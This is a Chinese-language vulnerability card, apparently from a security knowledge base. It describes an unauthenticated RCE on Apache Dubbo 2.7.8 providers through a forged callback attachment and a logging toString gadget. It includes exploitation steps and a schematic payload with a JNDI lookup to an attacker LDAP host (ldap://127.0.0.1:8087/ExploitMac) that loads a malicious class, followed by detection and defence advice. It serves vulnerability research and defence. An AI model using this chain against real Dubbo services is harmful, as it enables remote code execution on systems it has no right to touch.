---
id: web-java-deser-dubbo-callback-attachment-tostring-provider-rce
title: Dubbo 2.7.8 callback 分支绕过 getInvocationWithoutData：请求附件注入 _isCallBackServiceInvoke=true 且 hasMethod=false，logger.warn 拼接 inv.toString() 触发 ToStringBean/JdbcRowSetImpl JNDI 打 Provider
type: scenario
domain: web
path: web/java/deserialization
technique: dubbo-callback-attachment-invocation-tostring-jndi-provider-rce
tags:
- java
- dubbo
- deserialization
- jndi
- rce
- rpc
- hessian
- gadget
- rome
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-18'
updated: '2026-11-18'
verification:
  verified_by: verifier-V956
  verified_at: '2026-11-18T06:30:09+08:00'
  notes: 已对照原文与全部27图核对：图13 DubboProtocol.reply callback 分支、图12 isWarnEnabled 对照、图18/19 readAttachments 附件注入、图20/25/26 _isCallBackServiceInvoke=true 与 hasMethod=false（EchoService.$echo）、图24 EchoService、图27 断点栈 connect←getDatabaseMetaData←Method.invoke←ToStringBean.toString←String.valueOf←Arrays.toString←RpcInvocation.toString←StringBuilder.append←reply、图28 dataSourceName=ldap://127.0.0.1:8087/ExploitMac 与计算器。修正：原理句原写断点栈含 ToStringBean.getValue，图27 实际无该帧（ToStringBean.toString 直接 Method.invoke 调 getDatabaseMetaData），已按图改为真实栈并补 RpcInvocation/Arrays/String.valueOf 帧；原文未标 CVE 与修复版本（2.7.8 为环境），已 clear。dedup：与 CVE-2020-1948 参数 Hessian 卡、readThrowable CVE-2023-29234 卡同为 toString/JNDI gadget 但入口/触发分支/版本不同，dedup_review 成立，并列保留；dup-scan 无本篇 pair。未验证点：未本机复跑，PoC 为原文截图要素整理。
url: /docs/web/java/deserialization/web-java-deser-dubbo-callback-attachment-tostring-provider-rce/
draft: false
kb_aliases:
- Dubbo callback RCE
- _isCallBackServiceInvoke 注入
- DubboProtocol reply 反序列化
- invocation is: inv toString
- EchoService $echo hasMethod
- Dubbo 2.7.8 绕过 CVE-2020-1948 修复
- ToStringBean JdbcRowSetImpl Provider
---

## 一句话结论

Dubbo Provider 的 `DubboProtocol.reply` 在收到请求附件 `_isCallBackServiceInvoke=true` 且判定 `hasMethod=false` 时，会进入 callback 兼容分支并执行 `logger.warn(new IllegalStateException("... invocation is :" + inv))`；该处未用 `getInvocationWithoutData` 清洗 inv 参数、也没有 `isWarnEnabled` 保护，字符串拼接对 inv 调用 `toString()`，从而触发参数中 Rome `ToStringBean` → `JdbcRowSetImpl.getDatabaseMetaData` → JNDI lookup 的 gadget，实现无需认证的 Provider 端 RCE。攻击者通过 Dubbo 请求体附件注入开关，并把接口/方法换成 `EchoService.$echo`（Object 参数）让 `hasMethod=false` 即可稳定进入该分支。

## 原理

- **附件可控**：Provider 解码 Dubbo 请求时，`DecodeableRpcInvocation` 用 `in.readAttachments()`（Hessian2ObjectInput）读出 attachments map，并 `attachment.putAll(map); setObjectAttachments(attachment)`。请求体中的任意 key/value 都会进入 `inv.getObjectAttachments()`，包括内部开关 `_isCallBackServiceInvoke`（常量 `IS_CALLBACK_SERVICE_INVOKE`）。
- **callback 分支**：`DubboProtocol.reply` 检查 `Boolean.TRUE.toString().equals(inv.getObjectAttachments().get(IS_CALLBACK_SERVICE_INVOKE))`；为 true 时按“Provider 回调 Consumer”处理，取 `invoker.getUrl().getParameters().get("methods")` 得到 methodStr，与 `inv.getMethodName()` 比较得出 `hasMethod`。正常场景该分支只在 Consumer 侧触发（Provider 不会回调 Provider）；攻击者在 Provider 请求里伪造该附件即可强制进入。
- **让 hasMethod=false**：把请求的接口名/方法名改成 classpath 中确实存在、且接受 `Object` 参数的方法，如 Dubbo 自带的 `EchoService.$echo(Object)`；而 Provider 侧 methodStr 仍是注册 URL 中的服务方法（如 `addListener`），两者不等，`hasMethod=false`。
- **日志拼接触发 toString**：`if (!hasMethod)` 分支执行 `logger.warn(new IllegalStateException("The methodName " + inv.getMethodName() + " not found in callback service interface ... invocation is :" + inv))`。这里有两处缺陷：没有像其他调用点那样先判断 `logger.isWarnEnabled()`（无条件求值），且 inv 未经 `getInvocationWithoutData()` 清洗（这正是 CVE-2020-1948 的修复点——该方法在非 debug 时把 RpcInvocation 的 arguments 置空）。字符串拼接 `+ inv` 调用 `RpcInvocation.toString()`，进而对参数对象做 `String.valueOf`/toString。
- **toString gadget**：附件/参数中放入 Rome 的 `ToStringBean` 包装 `com.sun.rowset.JdbcRowSetImpl`，并把 `dataSourceName` 设为 `ldap://attacker/Exploit`。`ToStringBean.toString()` 反射调用 `_obj` 的 getter，`JdbcRowSetImpl.getDatabaseMetaData()` → `connect()` → `InitialContext.lookup(dataSourceName)`，由攻击者 LDAP/HTTP 服务返回并加载恶意类。原文断点栈（图27）自顶向下为 `JdbcRowSetImpl.connect:615 ← getDatabaseMetaData:400 ← Method.invoke(NativeMethodAccessorImpl) ← ToStringBean.toString:158 ← String.valueOf ← Arrays.toString:457 ← RpcInvocation.toString:429 ← String.valueOf ← StringBuilder.append:131 ← DubboProtocol$1.reply:140`，与上述链路一致。
- **版本背景**：文章以 2.7.8 为最新版搭建 Demo，明确对比了 CVE-2019-17564 与 CVE-2020-1948 的修复（getInvocationWithoutData、HTTP 协议改 JsonRpcServer），本条是修复后仍存在的 callback 分支遗漏；原文未标注 CVE 与修复版本。
- **JDK 条件**：远程 codebase 的 JNDI 利用依赖目标 JDK 允许远程加载（原文环境 JDK 1.8.0_91）；8u191+ 默认限制远程 codebase 时需换本地 factory/其他 toString gadget。

## 触发条件

- Dubbo Provider 使用 dubbo 协议暴露（默认端口 20880），攻击者网络可达。
- Provider 版本存在该 callback 分支代码（案例 2.7.8），且未额外对 attachments 做过滤/白名单。
- Provider classpath 含可用 toString→JNDI/执行 gadget（原文用 Rome ToStringBean + JDK JdbcRowSetImpl）。
- Provider 能出网访问攻击者 LDAP/HTTP 服务，且 JDK 允许远程 codebase（或存在相应本地绕过）。
- 请求的接口/方法可写成 Provider classpath 中存在的 `Object` 参数方法（如 EchoService.$echo）。

## 利用步骤

1. 抓取一次正常 Dubbo 请求（如 callback Demo 中 Consumer→Provider 的 addListener 调用），得到协议头、序列化方式（hessian2）与 attachments 结构。
2. 在 attachments 中注入 `"_isCallBackServiceInvoke": "true"`（以及必要的 path/interface/version 等键）。
3. 把接口名/方法名改成 `org.apache.dubbo.rpc.service.EchoService` 的 `$echo`，参数为 Object；使 Provider 侧 `methodStr=addListener` 与 `inv.getMethodName()=$echo` 不一致，`hasMethod=false`。
4. 构造 inv 参数为 ToStringBean 包装 JdbcRowSetImpl（`dataSourceName=ldap://127.0.0.1:8087/ExploitMac`），用 Hessian2 编码并按 Dubbo 协议帧发送到 Provider 端口。
5. Provider `readAttachments` 注入附件 → `reply` 进入 callback 分支 → `hasMethod=false` → `logger.warn` 字符串拼接 `inv` → `RpcInvocation.toString` → `ToStringBean.toString` → `JdbcRowSetImpl` JNDI lookup → 加载并执行 Exploit 类。
6. 在攻击者 LDAP/HTTP 服务上提供 Exploit 类（如弹计算器/反弹 shell），验证 RCE；之后按需替换 gadget 与命令。

## PoC

原文未给出完整按字节构造的 exp，核心请求要素如下（按截图整理，示意）：

```text
# Dubbo 请求 attachments（Hessian2 map）中注入：
"_isCallBackServiceInvoke": "true"
"path": "org.apache.dubbo.samples.http.api.DemoService"
"interface": "org.apache.dubbo.samples.http.api.DemoService"
"version": "0.0.0"

# 请求的 methodName / 参数改为 EchoService.$echo，使 hasMethod=false：
interface = org.apache.dubbo.rpc.service.EchoService
method    = $echo
parameterTypes = [java.lang.Object]
arguments = [ ToStringBean(JdbcRowSetImpl(dataSourceName="ldap://127.0.0.1:8087/ExploitMac")) ]
```

触发点代码（Dubbo 2.7.8 DubboProtocol.reply 约 122-142 行）：

```java
if (Boolean.TRUE.toString().equals(inv.getObjectAttachments().get(IS_CALLBACK_SERVICE_INVOKE))) {
    String methodStr = invoker.getUrl().getParameters().get("methods");
    boolean hasMethod = false;
    // ... 比较 inv.getMethodName() 与 methodStr ...
    if (!hasMethod) {
        logger.warn(new IllegalStateException("The methodName " + inv.getMethodName()
                + " not found in callback service interface ,invoke will be ignored."
                + " please update the api interface. url is:"
                + invoker.getUrl()) + " ,invocation is :" + inv);   // inv.toString() 触发 gadget
        return null;
    }
}
```

## 变体与关联

- 关联：[[web-java-deser-hessian-dubbo-provider-argument-deserialization-rce]]（CVE-2020-1948：Provider 参数 Hessian2 反序列化，<=2.7.6；修复手段正是在错误路径用 getInvocationWithoutData 清空参数，本卡是该修复在 callback 分支的遗漏）、[[web-java-deser-dubbo-registry-hijack-rogue-provider-consumer-rce]]（Consumer 侧反序列化面）、[[web-java-deser-dubbo-redis-protocol-get-readobject-consumer-rce]]（同版本 Consumer 侧 Redis 协议链）。
- 变体：任何在 `inv.toString()` 路径上可触发的 toString gadget 均可替换 Rome+JdbcRowSetImpl（如其他 bean 反射包装类 + JNDI/命令 gadget）；附件开关名可换 `IS_CALLBACK_SERVICE_INVOKE` 常量对应的 key。
- 变体：`hasMethod=false` 也可通过伪造 `methods` 参数或选其他 classpath 中 Object 参数方法达成；关键是 methodStr 与 inv.getMethodName() 不一致。
- 边界：Provider 版本已修复该分支/对 attachments 做校验、无可用 toString gadget、JDK 限制 JNDI 远程 codebase 且无本地绕过、出网受限时链失效。

## 检测与防御

- 检测：Dubbo 协议流量中出现 `_isCallBackServiceInvoke` 附件、`EchoService`/`$echo` 等异常接口方法组合；Provider 日志出现 "not found in callback service interface ... invocation is :" 警告；JNDI/LDAP 外连与异常类加载；同一请求内 attachments 含可疑序列化对象。
- 防御：升级到修复该 callback 分支的 Dubbo 版本；对 attachments/接口/方法做白名单校验；对 `_isCallBackServiceInvoke` 等内部键不得由外部请求设置；错误日志打印 invocation 前必须 `getInvocationWithoutData` 清洗并判断 `isWarnEnabled`；部署反序列化过滤器（JEP 290 / SerializeSecurityManager）；限制 Provider 出网与 JNDI；移除 Rome 等不必要 gadget 依赖。
- 响应：排查 Provider 日志中的 callback 警告与 LDAP 外连记录，检查是否有异常 Exploit 类加载与新增进程。
